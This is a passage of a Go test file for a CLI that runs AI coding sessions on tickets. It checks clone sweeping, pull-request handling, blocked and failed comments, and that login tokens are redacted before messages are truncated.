package run

import (
	"context"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/saasyville/saasy-cli/internal/codehost"
	"github.com/saasyville/saasy-cli/internal/config"
	"github.com/saasyville/saasy-cli/internal/gate"
	"github.com/saasyville/saasy-cli/internal/policy"
	"github.com/saasyville/saasy-cli/internal/runner"
	"github.com/saasyville/saasy-cli/internal/ticket"
	"github.com/saasyville/saasy-cli/internal/vcs"
)

// askedNot is the sweep's ask of a clone where the record answers first: being
// asked fails the test.
func askedNot(t *testing.T) func(string, string) (vcs.Tips, error) {
	return func(run, branch string) (vcs.Tips, error) {
		t.Errorf("the clone of %s was asked about %s, though its record answers", run, branch)
		return vcs.Tips{}, errors.New("not to be asked")
	}
}

// Where this machine's kept record names neither a verified nor a refused
// commit and does not say pushed, the sweep asks the clone, by the record's
// branch; a record that says pushed removes the clone unasked. The clone is
// kept when its branch or its HEAD stands at a commit other than the record's
// base, when the branch is not advertised or HEAD is unborn, and when it
// cannot be asked; and it is removed only when both stand at the base. Each
// reason is said whole, a commit other than the base "not at its base", which
// may be behind it, and an unborn HEAD as that; a HEAD with no commit in the
// answer is unborn or not advertised, since the clone's config can hide HEAD
// too.
func TestTheSweepAsksTheCloneWhereTheRecordNamesNoCommit(t *testing.T) {
	t.Parallel()
	base, work := strings.Repeat("b", 40), strings.Repeat("e", 40)
	rec := &ticket.RunRecord{Branch: "agent/api/ex-3f9a1c2", BaseCommit: base}
	const unknown = ", so whether it holds work origin does not is not known"
	for _, c := range []struct {
		name string
		tips vcs.Tips
		err  error
		want string
	}{
		{"its branch at another commit", vcs.Tips{Branch: work, Head: work}, nil, "its branch is at eeeeeeeeee, not at its base, and may hold work origin does not"},
		{"its HEAD elsewhere, its branch at its base", vcs.Tips{Branch: base, Head: work}, nil, "its HEAD is at eeeeeeeeee, not at its base, and may hold work origin does not"},
		{"its branch not advertised", vcs.Tips{Head: base}, nil, "its branch could not be read from the clone" + unknown},
		{"its HEAD unborn or not advertised", vcs.Tips{Branch: base}, nil, "its HEAD is unborn or not advertised" + unknown},
		{"an answer with neither", vcs.Tips{}, nil, "its branch could not be read from the clone" + unknown},
		{"ls-remote failing", vcs.Tips{}, errors.New("git ls-remote: fatal: not a git repository"), "the clone could not be asked where its branch is (git ls-remote: fatal: not a git repository)" + unknown},
		{"both at the base", vcs.Tips{Branch: base, Head: base}, nil, ""},
	} {
		if got := spare(rec, c.tips, c.err); got != c.want {
			t.Errorf("%s: %q, want %q", c.name, got, c.want)
		}
	}

	p := config.Paths{Root: t.TempDir()}
	keep := func(id string, change func(r *ticket.RunRecord)) string {
		r := &ticket.RunRecord{RunID: id, SchemaVersion: ticket.SchemaVersion, Project: "proj", Ticket: "ex-3f9a1c2", RunEntry: claude, Attempt: ticket.AttemptFirst,
			StartedAt: time.Now(), Machine: "host-a", Status: ticket.StatusInProgress, BuilderPart: ticket.BuilderPart{Builder: "api", Gate: []ticket.GateResult{}, Branch: rec.Branch, BaseCommit: base}}
		change(r)
		(&attempt{rec: r, dir: p.Run(id)}).keep("")
		return id
	}
	killed := keep("0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e81", func(*ticket.RunRecord) {})
	pushed := keep("0b5c1c9e-6a53-4c5e-9a55-2f4c8a1d7e82", func(r *ticket.RunRecord) {
		r.Status, r.Failure, r.VerifiedCommit, r.Pushed = ticket.StatusFailed, &ticket.RunFailure{Stage: StageGate, Reason: "x"}, work, true
	})
	var asked []string
	ask := func(run, branch string) (vcs.Tips, error) {
		asked = append(asked, run+" "+branch)
		return vcs.Tips{Branch: work, Head: work}, nil
	}
	if got := unpushed(p, ask)(killed); !strings.HasPrefix(got, "its branch is at eeeeeeeeee") || !slices.Equal(asked, []string{killed + " " + rec.Branch}) {
		t.Errorf("a run killed before its verifying write: %q; asked %q", got, asked)
	}
	if got := unpushed(p, askedNot(t))(pushed); got != "" {
		t.Errorf("a record that says pushed: %q", got)
	}
}

// Collect leaves a commit's subject, a trailer's value, and the branch the
// clone is on whole in its refusal, and the run cuts each to its bound, 72,
// 40, and 120 runes, only once its secrets are out of it, so a secret across a
// cut leaves no rune of itself. The control: a cut before the search, as
// Collect made it, leaves a prefix no search finds.
func TestARefusalsWordsAreCutAfterTheirSecretsAreOut(t *testing.T) {
	t.Parallel()
	a := &attempt{secrets: []held{{"the login token", runner.Secret(testLogin)}}}
	for _, c := range []struct {
		name, before string
		err          error
		max          int
	}{
		{"a commit's subject", strings.Repeat("s", 60), vcs.ErrTrailer, 72},
		{"a trailer's value", strings.Repeat("v", 30), vcs.ErrTrailer, 40},
		{"the branch the clone is on", strings.Repeat("b", 110), vcs.ErrWrongBranch, 120},
	} {
		words := c.before + testLogin + " and on"
		err := &vcs.Refusal{Err: c.err, Parts: []vcs.Part{{Text: "it said "}, {Text: words, Max: c.max}, {Text: "; and saasy's own words"}}}
		got := a.said(err)
		if strings.Contains(got, testLogin[:5]) || !strings.Contains(got, "it said `"+c.before+"[the login") || !strings.HasSuffix(got, "...`; and saasy's own words") || !errors.Is(err, c.err) {
			t.Errorf("%s: %q", c.name, got)
		}
		if control := clipRunes(words, c.max, "..."); redact(control, a.secrets) != control || !strings.Contains(control, testLogin[:5]) {
			t.Errorf("%s, the control: a cut before the search leaves %q", c.name, control)
		}
	}
	if plain := errors.New("fetching the branch: exit status 128"); a.said(plain) != plain.Error() {
		t.Errorf("another error is said as it is: %q", a.said(plain))
	}
}

// In fail's order: the last message a failed session's end carries into the
// ticket's comment is made printable, then has the run's secrets taken out,
// then is cut, so a carriage return inside a secret, which the filter takes
// out, leaves no rune of it, and the secret is taken out where it stands, with
// the words around it.
func TestAFailedSessionsLastMessageIsMadePrintableFirst(t *testing.T) {
	t.Parallel()
	secrets := []held{{"the login token", runner.Secret(testLogin)}}
	said := endedAs(runner.RunResult{Outcome: "error_during_execution", ExitStatus: 1, Summary: "before " + testLogin[:10] + "\r" + testLogin[10:] + " after"}, secrets)
	if strings.Contains(said, testLogin[:5]) || !strings.HasSuffix(said, "; its last message: before [the login token removed] after") {
		t.Errorf("the session's end: %q", said)
	}
}

// A failed session that left no last message, as one a budget ended mid-turn
// can, is said to have left none, and not "its last message:" with nothing
// after it; so is one whose last message is white space alone.
func TestASessionThatLeftNoLastMessageIsSaidToHaveLeftNone(t *testing.T) {
	t.Parallel()
	for _, summary := range []string{"", " \n\t"} {
		said := endedAs(runner.RunResult{Outcome: "error_max_budget_usd", ExitStatus: 1, Summary: summary}, testSecrets())
		if want := `the session ended as "error_max_budget_usd" with exit status 1; it left no last message`; said != want {
			t.Errorf("the end of a session whose last message is %q: %q, want %q", summary, said, want)
		}
	}
}

// blockedAt is a run of the claimed one's ticket moved to verifying with its
// commit verified and pushed, for its end to be written.
func blockedAt(t *testing.T) (*ticket.Service, *attempt, config.Paths) {
	t.Helper()
	p := config.Paths{Root: t.TempDir()}
	svc, rec := claimedRun(t, p, config.Limits{RunTimeout: config.Duration(10 * time.Minute)}.WithDefaults())
	a := &attempt{ctx: t.Context(), own: svc.As(config.ActorSaasy, boundRun), rec: rec, res: &Result{}, now: time.Now, dir: p.Run(boundRun)}
	rec.VerifiedCommit, rec.Pushed = strings.Repeat("a", 40), true
	if err := a.move([]string{ticket.StatusInProgress}, ticket.StatusVerifying, ""); err != nil {
		t.Fatal(err)
	}
	return svc, a, p
}

// A blocked end says its cause once, in its comment and its error: a
// declaration's account of the end starts with the cause's own words, which
// are taken off its front.
func TestABlockedEndSaysItsCauseOnce(t *testing.T) {
	t.Parallel()
	svc, a, _ := blockedAt(t)
	a.rec.SessionEnd, a.rec.Declared = ticket.SessionDeclared, "cannot-complete"
	own := ownWords(ticket.SessionDeclared, "")
	_, err := a.block(own, "the Builder declared its ticket failed: cannot-complete: the spec names a file that does not exist", "")
	got, rerr := svc.Store.ReadTicket(a.rec.Ticket)
	if rerr != nil || got.Status != ticket.StatusBlocked || err == nil || strings.Count(err.Error(), "the Builder declared") != 1 {
		t.Fatalf("the end: %v; the ticket %+v, %v", err, got, rerr)
	}
	if last := got.Comments[len(got.Comments)-1].Text; strings.Count(last, "the Builder declared") != 1 ||
		!strings.Contains(last, ": the Builder declared its ticket failed: cannot-complete: the spec names a file that does not exist. The branch ") {
		t.Errorf("the comment: %q", last)
	}
}

// FailDead writes what the run's own write would have. A copy left blocked
// carries the Builder's declared reason and the session's last message from
// the record; a failure of a copy that says pushed names the branch at origin,
// as the run's own failure does.
func TestADeadRunsCommentSaysWhatTheRunsWouldHave(t *testing.T) {
	t.Parallel()
	at := time.Date(2026, 10, 15, 11, 30, 0, 0, time.UTC)
	svc, a, p := blockedAt(t)
	copy, err := Kept(p, boundRun)
	if err != nil {
		t.Fatal(err)
	}
	copy.Status, copy.SessionEnd, copy.Declared, copy.LastMessage = ticket.StatusBlocked, ticket.SessionDeclared, "cannot-complete", "the spec names a file that does not exist"
	moved, _, err := FailDead(t.Context(), svc, copy, reasonGoneForTest, at)
	if err != nil {
		t.Fatal(err)
	}
	if last := moved.Comments[len(moved.Comments)-1].Text; !strings.Contains(last, "ended blocked on host-a: the Builder declared its ticket failed: cannot-complete; its last message: the spec names a file that does not exist. The branch "+a.rec.Branch+" is at origin at aaaaaaaaaa.") {
		t.Errorf("the blocked comment: %q", last)
	}

	svc, a, p = blockedAt(t)
	if copy, err = Kept(p, boundRun); err != nil {
		t.Fatal(err)
	}
	moved, _, err = FailDead(t.Context(), svc, copy, reasonGoneForTest, at)
	if err != nil {
		t.Fatal(err)
	}
	if last := moved.Comments[len(moved.Comments)-1].Text; last != "Run "+boundRun+" failed at run on host-a: "+reasonGoneForTest+"\nThe branch "+a.rec.Branch+" is at origin at aaaaaaaaaa." {
		t.Errorf("the failure's comment: %q", last)
	}
}

// reasonGoneForTest is a dead run's reason, as the daemon gives it.
const reasonGoneForTest = "the run's process is gone"

// A gate-again's refusal of a last run failed at a stage it takes up no run of
// says that no commit was verified only when that is so; a session's failure
// whose commit was verified, its branch pushed, is said as that.
func TestAGateAgainsRefusalSaysWhetherACommitWasVerified(t *testing.T) {
	t.Parallel()
	prev := &ticket.RunRecord{RunID: boundRun}
	if got := notTakenUp(prev, StageSession); got != "its last run, "+boundRun+", failed at session, with no commit of it verified, so there is nothing to judge again" {
		t.Errorf("with no commit verified: %q", got)
	}
	prev.VerifiedCommit = strings.Repeat("a", 40)
	if got := notTakenUp(prev, StageSession); strings.Contains(got, "no commit") || got != "its last run, "+boundRun+", failed at session after verifying its commit aaaaaaaaaa, and a gate-again takes up no run failed at session" {
		t.Errorf("with a commit verified: %q", got)
	}
}

// movedHost is a code host for judge alone: it opens the pull request at head,
// whatever was pushed, and records each text said on it, or refuses it with
// refused, onComment running once it is said and within the time the comment's
// context had left. It lists all as the branch's pull requests in any state,
// refused with allErr. Asked under a context that has ended, it answers that
// context's error, as an adapter's client does.
type movedHost struct {
	codehost.Host
	head      string
	said      []string
	refused   error
	onComment func()
	within    time.Duration
	all       []codehost.PullState
	allErr    error
	opens     int
}

func (h *movedHost) Credential(context.Context, codehost.Repo) (codehost.Credential, error) {
	return codehost.Credential{Token: "ghs_aTokenOfTheStage"}, nil
}

func (h *movedHost) OpenPR(context.Context, codehost.Credential, codehost.PullRequest) (codehost.Opened, error) {
	h.opens++
	return codehost.Opened{URL: "https://github.com/org/api/pull/7", Number: 7, Head: h.head}, nil
}

func (h *movedHost) Comment(ctx context.Context, _ codehost.Repo, number int, text string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	h.said = append(h.said, fmt.Sprintf("%d: %s", number, text))
	if deadline, ok := ctx.Deadline(); ok {
		h.within = time.Until(deadline)
	}
	if h.onComment != nil {
		h.onComment()
	}
	return h.refused
}

func (h *movedHost) PullsFor(ctx context.Context, _ codehost.Repo, _, _ string) ([]codehost.PullState, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return h.all, h.allErr
}

// RequestReview answers as Comment does; judge asks no reviewer again, so
// nothing of it is recorded.
func (h *movedHost) RequestReview(context.Context, codehost.Repo, int, string) error {
	return h.refused
}

// OpenPullFor answers no pull request open for any branch: judge opens one.
func (h *movedHost) OpenPullFor(ctx context.Context, _ codehost.Repo, _, _ string) (codehost.PullState, error) {
	return codehost.PullState{}, ctx.Err()
}

// passingGate is a gate that passes whatever it is shown.
type passingGate struct{}

func (passingGate) Run(context.Context, gate.Spec) (gate.Report, error) {
	return gate.Report{Passed: true}, nil
}

// existingGate is a gate that keeps the spec it was handed and passes, with
// the anti-cheat's finding a note where the spec carries the ticket's
// tests_for_existing_code, as the gate makes it.
type existingGate struct{ spec *gate.Spec }

func (g existingGate) Run(_ context.Context, spec gate.Spec) (gate.Report, error) {
	*g.spec = spec
	return gate.Report{Passed: true, ExistingCode: spec.TestsForExistingCode, Results: []gate.Result{{Check: gate.CheckAntiCheat, Passed: true}}}, nil
}

// The run hands the ticket's tests_for_existing_code to the gate, and where
// the gate made its anti-cheat's finding a note, the ticket's comment at
// in_review and the pull request's body each carry one line naming the switch
// and that those tests were not shown to fail; nothing is said without it.
func TestTheRunHandsTheSwitchToTheGateAndSaysItsNote(t *testing.T) {
	t.Parallel()
	for _, existing := range []bool{true, false} {
		svc, a, p := blockedAt(t)
		tk, err := svc.Update(t.Context(), a.rec.Ticket, "switch", func(x *ticket.Ticket) error {
			x.TestsForExistingCode = existing
			return nil
		})
		if err != nil {
			t.Fatal(err)
		}
		var spec gate.Spec
		d := &Driver{Paths: p, Config: config.Default(), Gate: existingGate{&spec}}
		res, err := d.judge(a, judged{
			ticket: tk, host: &movedHost{head: a.rec.VerifiedCommit}, hostRepo: codehost.Repo{Host: codehost.GitHubHost, Owner: "org", Name: "api"},
			repo:      vcs.BuilderRepo{Clone: filepath.Join(t.TempDir(), "clone")},
			collected: vcs.Collected{Branch: vcs.Branch{Name: a.rec.Branch, Ticket: tk.ID, Base: a.rec.BaseCommit}, Tip: a.rec.VerifiedCommit},
			runDir:    p.Run(boundRun), home: t.TempDir(), warn: func(string, ...any) {},
		}, tk, "")
		got, rerr := svc.Store.ReadTicket(tk.ID)
		if err != nil || res.Status != ticket.StatusInReview || rerr != nil || spec.TestsForExistingCode != existing {
			t.Fatalf("switch %v: %+v, %v; the ticket %+v, %v; the spec's switch %v", existing, res, err, got, rerr, spec.TestsForExistingCode)
		}
		comment := got.Comments[len(got.Comments)-1].Text
		body, err := os.ReadFile(filepath.Join(p.Run(boundRun), pullRequestFile))
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(comment, "\n"+existingLine) != existing || strings.Contains(string(body), "\n- the ticket says its tests are for code that exists (tests_for_existing_code): the gate's anti-cheat found the new or changed tests passing on the base commit, so those tests were not shown to fail without this change.\n") != existing {
			t.Errorf("switch %v: the comment %q; the body:\n%s", existing, comment, body)
		}
	}
}

// A pull request the host answers at another head than the verified commit
// fails the run at pull-request, its comment on the ticket naming nothing of
// origin, which the host has just contradicted, and the run says on the pull
// request the commit its gate judged and the head the host answered. A refusal
// of that comment, a 403, leaves the failure as it is, and is a warning in the
// run's output and on the ticket.
func TestAHeadTheHostAnswersElsewhereIsSaidOnThePullRequest(t *testing.T) {
	t.Parallel()
	verified, moved := strings.Repeat("a", 40), strings.Repeat("e", 40)
	end := func(t *testing.T, refused error) (*movedHost, *ticket.RunRecord, string, []string) {
		svc, a, p := blockedAt(t)
		var warned []string
		a.warn = func(format string, args ...any) { warned = append(warned, fmt.Sprintf(format, args...)) }
		host := &movedHost{head: moved, refused: refused}
		tk, err := svc.Store.ReadTicket(a.rec.Ticket)
		if err != nil {
			t.Fatal(err)
		}
		d := &Driver{Paths: p, Config: config.Default(), Gate: passingGate{}}
		res, err := d.judge(a, judged{
			ticket: tk, host: host, hostRepo: codehost.Repo{Host: codehost.GitHubHost, Owner: "org", Name: "api"},
			repo:      vcs.BuilderRepo{Clone: filepath.Join(t.TempDir(), "clone")},
			collected: vcs.Collected{Branch: vcs.Branch{Name: a.rec.Branch, Ticket: tk.ID, Base: a.rec.BaseCommit}, Tip: verified},
			runDir:    p.Run(boundRun), home: t.TempDir(), warn: a.warn,
		}, tk, "")
		got, rerr := svc.Store.ReadTicket(tk.ID)
		if err == nil || res.Failure == nil || res.Failure.Stage != StagePR || rerr != nil || got.Status != ticket.StatusFailed {
			t.Fatalf("the run: %+v, %v; the ticket %+v, %v", res, err, got, rerr)
		}
		return host, a.rec, got.Comments[len(got.Comments)-1].Text, warned
	}

	host, rec, comment, warned := end(t, nil)
	if len(host.said) != 1 || !strings.HasPrefix(host.said[0], "7: ") || !strings.Contains(host.said[0], "its gate judged commit "+verified+", and the host answers this pull request's head as "+moved) ||
		!strings.Contains(host.said[0], "failed at pull-request") || !strings.Contains(host.said[0], "a person settles") {
		t.Errorf("said on the pull request: %q", host.said)
	}
	if strings.Contains(comment, "is at origin at") || !strings.Contains(comment, "the host answers its head as "+moved+", not the verified commit "+verified) || len(warned) != 0 {
		t.Errorf("the ticket's comment: %q; warned %q", comment, warned)
	}

	// Each world files its own ticket, whose branch the reason names.
	_, refusedRec, refusedComment, warned := end(t, errors.New("commenting on pull request 7 of org/api: GitHub answered 403"))
	refused := *refusedRec.Failure
	refused.Reason = strings.ReplaceAll(refused.Reason, refusedRec.Branch, rec.Branch)
	if refused != *rec.Failure || len(warned) != 1 || !strings.Contains(warned[0], "GitHub answered 403") || !strings.HasSuffix(refusedComment, "\n"+warned[0]) {
		t.Errorf("a comment refused: %+v (was %+v); warned %q; the ticket's comment %q", refusedRec.Failure, rec.Failure, warned, refusedComment)
	}
}

// Each question the sweep asks of a clone has a bound of its own, made from
// the run's context: an answer not had within it is an error that names the
// bound, on which the clone is spared; a stop of the run's still ends the
// question, and is not said as the bound.
func TestTheSweepsQuestionHasABoundOfItsOwn(t *testing.T) {
	was := askTimeout
	askTimeout = 100 * time.Millisecond
	t.Cleanup(func() { askTimeout = was })
	hang := func(ctx context.Context) (vcs.Tips, error) {
		<-ctx.Done()
		return vcs.Tips{}, errors.New("git ls-remote: signal: terminated")
	}
	started := time.Now()
	_, err := asked(t.Context(), hang)
	if err == nil || err.Error() != "it did not answer within 100ms: git ls-remote: signal: terminated" || time.Since(started) > 5*time.Second {
		t.Errorf("a clone that does not answer: %v, after %s", err, time.Since(started))
	}
	if why := spare(&ticket.RunRecord{}, vcs.Tips{}, err); !strings.HasPrefix(why, "the clone could not be asked where its branch is (it did not answer within 100ms: ") {
		t.Errorf("spared as %q", why)
	}
	stopped, stop := context.WithCancel(t.Context())
	stop()
	if _, err := asked(stopped, hang); err == nil || strings.Contains(err.Error(), "within") {
		t.Errorf("a stopped run's question: %v", err)
	}
}

// lastComment is the last comment on the ticket of a's run.
func lastComment(t *testing.T, svc *ticket.Service, a *attempt) string {
	t.Helper()
	got, err := svc.Store.ReadTicket(a.rec.Ticket)
	if err != nil {
		t.Fatal(err)
	}
	return got.Comments[len(got.Comments)-1].Text
}

// A blocked end says its cause once in every form. A declaration followed by a
// launch error is said by the declared reason and then the error, with no
// second "the Builder declared"; the run's time limit is not said again, by
// the context, before words that say it.
func TestABlockedEndAfterALaunchErrorOrAtTheTimeLimitSaysItsCauseOnce(t *testing.T) {
	t.Parallel()
	svc, a, _ := blockedAt(t)
	a.rec.SessionEnd, a.rec.Declared = ticket.SessionDeclared, "cannot-complete"
	ended, told := launchEnded("claude code session x was stopped at its 1h0m0s time limit", "the Builder declared its ticket failed: cannot-complete: the spec names a file that does not exist")
	_, err := a.block(ownWords(ticket.SessionDeclared, ""), told, "")
	if last := lastComment(t, svc, a); err == nil || strings.Count(err.Error(), "the Builder declared") != 1 || strings.Count(last, "the Builder declared") != 1 ||
		!strings.Contains(last, ": the Builder declared its ticket failed: cannot-complete: the spec names a file that does not exist. After that, claude code session x was stopped at its 1h0m0s time limit. The branch ") {
		t.Errorf("a declaration, then a launch error: %v; %q", err, last)
	}
	if !strings.HasPrefix(ended, "claude code session x was stopped at its 1h0m0s time limit. Before that, the Builder declared") {
		t.Errorf("the failure's words: %q", ended)
	}

	svc, a, _ = blockedAt(t)
	limited, cancel := context.WithCancelCause(t.Context())
	cancel(&TimeLimitError{Limit: config.Duration(time.Hour)})
	a.ctx, a.rec.SessionEnd = limited, ticket.SessionTimeLimit
	_, err = a.block(ownWords(ticket.SessionTimeLimit, ""), "claude code session x was cancelled; its output so far is in /run", "")
	if last := lastComment(t, svc, a); err == nil || strings.Count(err.Error(), "time limit") != 1 || strings.Count(last, "time limit") != 1 ||
		!strings.Contains(last, ": the run's time limit passed: claude code session x was cancelled; its output so far is in /run. The branch ") {
		t.Errorf("the run's time limit: %v; %q", err, last)
	}
}

// A blocked end at its session's budget, turns, or own time limit, or at the
// run's bound, names the gate-again beside the person's ready in its comment
// and its error, and so does the comment FailDead writes from this machine's
// copy; a blocked end a gate-again does not take up names it nowhere: a
// declared end, a session at its structured output's retries, and a session
// stopped for breaking the run's rules.
func TestABlockedEndNamesTheGateAgainWhereOneTakesItsCommitUp(t *testing.T) {
	t.Parallel()
	limited, cancel := context.WithCancelCause(t.Context())
	cancel(&TimeLimitError{Limit: config.Duration(time.Hour)})
	for _, c := range []struct {
		name, end, outcome, declared string
		ctx                          context.Context
		named                        bool
	}{
		{"the budget", ticket.SessionCap, "error_max_budget_usd", "", nil, true},
		{"the turns", ticket.SessionCap, "error_max_turns", "", nil, true},
		{"the run's bound", ticket.SessionTimeLimit, "", "", limited, true},
		{"the session's own time limit", ticket.SessionOwnTimeLimit, "", "", nil, true},
		{"the structured output's retries", ticket.SessionCap, "error_max_structured_output_retries", "", nil, false},
		{"a declared end", ticket.SessionDeclared, "", "cannot-complete", nil, false},
		{"a stop", ticket.SessionStopped, "", "", nil, false},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			svc, a, p := blockedAt(t)
			if c.ctx != nil {
				a.ctx = c.ctx
			}
			a.rec.SessionEnd, a.rec.Outcome, a.rec.Declared = c.end, c.outcome, c.declared
			_, err := a.block(ownWords(c.end, c.outcome), "", "")
			again := "`saasy run " + a.rec.Ticket + " --gate-again`"
			last := lastComment(t, svc, a)
			if err == nil || strings.Contains(err.Error(), again) != c.named || strings.Contains(last, again) != c.named {
				t.Errorf("the gate-again named %v: %v; %q", c.named, err, last)
			}
			if c.named && (!strings.Contains(last, "continues the branch; a comment before it is the Builder's input. Or "+again+" judges the commit aaaaaaaaaa as it stands, with no new session.") ||
				!strings.Contains(err.Error(), "continues it, or "+again+" judges its commit as it stands, with no new session")) {
				t.Errorf("the way on: %v; %q", err, last)
			}
			copy, kerr := Kept(p, boundRun)
			if kerr != nil {
				t.Fatal(kerr)
			}
			if said := blockedComment(copy, "host-a", ""); strings.Contains(said, again) != c.named {
				t.Errorf("the comment written from this machine's copy: %q", said)
			}
		})
	}
}

// The launcher's errors for a refused login and for a result with no first
// message quote nothing of the session, and the run says its last message, a
// secret across its byte 2000, through endedAs: made printable, redacted, then
// cut, so no rune of the secret reaches the record or the comment.
func TestALaunchErrorsLastMessageIsSaidByTheRun(t *testing.T) {
	t.Parallel()
	said := strings.Repeat("y", 1995) + testLogin + " and on"
	for _, launchErr := range []string{
		"claude code session x stopped because the CLI had no usable login",
		"claude code session x ended without saying which tools it had, so its run cannot be trusted; see stream.jsonl",
	} {
		svc, a, _ := blockedAt(t)
		a.secrets = []held{{"the login token", runner.Secret(testLogin)}}
		session := runner.RunResult{Outcome: "success", Failed: true, ExitStatus: 1, Duration: time.Minute, Summary: said, End: runner.EndVendor}
		recordSession(a.rec, session)
		_, err := a.fail(StageSession, launchErr+launchSaid(session, a.secrets))
		last := lastComment(t, svc, a)
		for what, got := range map[string]string{"the comment": last, "the reason": a.rec.Failure.Reason, "the last message": a.rec.LastMessage, "the error": err.Error()} {
			if strings.Contains(got, testLogin[:5]) || strings.Contains(got, testLogin[len(testLogin)-5:]) {
				t.Errorf("%s holds a part of the secret: %q", what, got)
			}
		}
		if !strings.Contains(last, launchErr+"; the session ended as \"success\" with exit status 1; its last message: yyyy") {
			t.Errorf("the comment does not say the last message: %q", last)
		}
	}
}

// The end of a session's standard error that the run quotes, for a vendor's
// end with no result, is read with a margin before it, made printable, has the
// secrets taken out, and only then is cut to six hundred runes from its end,
// without saasy's own sweep line: a tail that begins inside a secret quotes
// none of it. The control: a cut before the search leaves the secret's end.
func TestAStandardErrorTailQuotesNoPartOfASecret(t *testing.T) {
	t.Parallel()
	secrets := []held{{"the login token", runner.Secret(testLogin)}}
	after := strings.Repeat("z", lastMessageMax-10)
	written := strings.Repeat("w", 5000) + testLogin + after + "\n"
	path := filepath.Join(t.TempDir(), "stderr.log")
	if err := os.WriteFile(path, []byte(written+policy.SweepLine(0, true, nil)+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	end := testLogin[len(testLogin)-8:]
	got := stderrTail(path, secrets)
	if strings.Contains(got, end) || strings.Contains(got, "saasy-sweep") || !strings.HasSuffix(got, after) || !strings.HasPrefix(got, "...") || len([]rune(got)) > lastMessageMax+3 {
		t.Errorf("the tail: %q", got)
	}
	if runes := []rune(strings.TrimSpace(written)); !strings.Contains(string(runes[len(runes)-lastMessageMax:]), end) {
		t.Error("the control: a cut before the search leaves nothing of the secret")
	}
	if s := launchSaid(runner.RunResult{End: runner.EndVendor, StderrPath: path}, secrets); s != "; its standard error ends: "+got {
		t.Errorf("a vendor's end with no result: %q", s)
	}
}

// A read of a session's standard error that began inside the file may have
// begun inside a secret, and the margin's first runes of what it read are left
// out whatever the length of what is left: a held token the read cut into,
// followed by a short line and more than two kilobytes of blank lines, which
// the trim takes out, leaves no rune of the token in the tail, and neither
// does one followed by other held secrets, whose names are shorter than they
// are; the tail is a part of what follows the token. A file shorter than the
// read is quoted whole, redacted.
func TestAStandardErrorTailLeavesOutWhatTheReadCutInto(t *testing.T) {
	t.Parallel()
	secrets := testSecrets()
	margin := 0
	for _, nd := range needlesFor(secrets) {
		margin = max(margin, len(nd.bytes))
	}
	read := lastMessageMax*utf8.UTFMax + margin
	const line = "error: the vendor answered 529, overloaded, ten times over, and the CLI gave up before its first turn; nothing reached the stream"
	sweep := policy.SweepLine(0, true, nil) + "\n"
	cut := len(testLogin) / 2
	for _, c := range []struct{ name, after string }{
		{"a short line", "\n" + line + "\n"},
		{"other held secrets, then a short line", testGitHub + " " + testBridge + " " + testGitHub + " " + testBridge + "\n" + line + "\n"},
	} {
		// The read begins halfway into the token: what follows it fills the
		// rest of the read, in blank lines after the line.
		blank := read - (len(testLogin) - cut) - len(c.after) - len(sweep)
		if blank <= 2048 {
			t.Fatalf("%s: %d bytes of blank lines, not more than two kilobytes", c.name, blank)
		}
		rest := c.after + strings.Repeat("\n", blank) + sweep
		written := strings.Repeat("w", 3000) + testLogin + rest
		if !strings.HasPrefix(written[len(written)-read:], testLogin[cut:]) {
			t.Fatalf("%s: the read does not begin inside the token", c.name)
		}
		path := filepath.Join(t.TempDir(), "stderr.log")
		if err := os.WriteFile(path, []byte(written), 0o600); err != nil {
			t.Fatal(err)
		}
		got := stderrTail(path, secrets)
		following := strings.TrimSpace(redact(printable(policy.WithoutSweepLines(rest)), secrets))
		if shown, ok := strings.CutPrefix(got, "..."); !ok || shown == "" || !strings.HasSuffix(following, shown) {
			t.Errorf("%s: the tail %q holds more than what follows the token, %q", c.name, got, following)
		}
	}

	path := filepath.Join(t.TempDir(), "stderr.log")
	if err := os.WriteFile(path, []byte("the CLI crashed: "+testLogin+" was refused\n"+sweep), 0o600); err != nil {
		t.Fatal(err)
	}
	if got := stderrTail(path, secrets); got != "the CLI crashed: [the login token removed] was refused" {
		t.Errorf("a file shorter than the read: %q", got)
	}
}

// The run's endedAs cuts a failed session's last message to six hundred runes
// once its secrets are out, so a held secret across the cut leaves no rune of
// itself. The control: a cut before the search leaves the secret's prefix.
func TestASecretAcrossTheLastMessagesCutLeavesNoRune(t *testing.T) {
	t.Parallel()
	secrets := []held{{"the login token", runner.Secret(testLogin)}}
	summary := strings.Repeat("y", lastMessageMax-10) + testLogin + " and on"
	said := endedAs(runner.RunResult{Outcome: "error_during_execution", ExitStatus: 1, Summary: summary}, secrets)
	if want := "the session ended as \"error_during_execution\" with exit status 1; its last message: " + strings.Repeat("y", lastMessageMax-10) + "[the login..."; said != want {
		t.Errorf("the session's end: %q", said)
	}
	if control := clipRunes(summary, lastMessageMax, "..."); !strings.Contains(control, testLogin[:10]) || redact(control, secrets) != control {
		t.Errorf("the control: a cut before the search leaves %q", control)
	}
}

// A refused call's input, which the launcher keeps whole, is cut to two
// thousand runes in the record only once the run's secrets are out of it, so a
// secret across the cut leaves none of itself.
func TestARefusedCommandIsCutAfterItsSecretsAreOut(t *testing.T) {
	t.Parallel()
	command := strings.Repeat("x", denialMax-5) + testLogin + " and on"
	rec := &ticket.RunRecord{RunID: boundRun}
	recordSession(rec, runner.RunResult{Duration: time.Minute, Denials: []runner.Denial{{Tool: "Bash", Input: command}}})
	a := &attempt{rec: rec, secrets: []held{{"the login token", runner.Secret(testLogin)}}}
	a.scrub()
	a.scrub()
	if got := rec.Denials[0].Input; strings.Contains(got, testLogin[:5]) || len([]rune(got)) != denialMax+3 || !strings.HasPrefix(got, strings.Repeat("x", denialMax-5)+"[") {
		t.Errorf("the refused command on the record: %q", got)
	}
}

// FailDead's failure comment is the one the run's own would have been: it
// lists what the session left uncommitted, and names nothing of origin for a
// copy failed at pull-request because the host answered another head, which
// the run's own leaves off too; another failure names the branch at origin, as
// before.
func TestADeadRunsFailureCommentIsTheRunsOwn(t *testing.T) {
	t.Parallel()
	at := time.Date(2026, 10, 16, 9, 0, 0, 0, time.UTC)
	for _, c := range []struct {
		stage, reason, end string
	}{
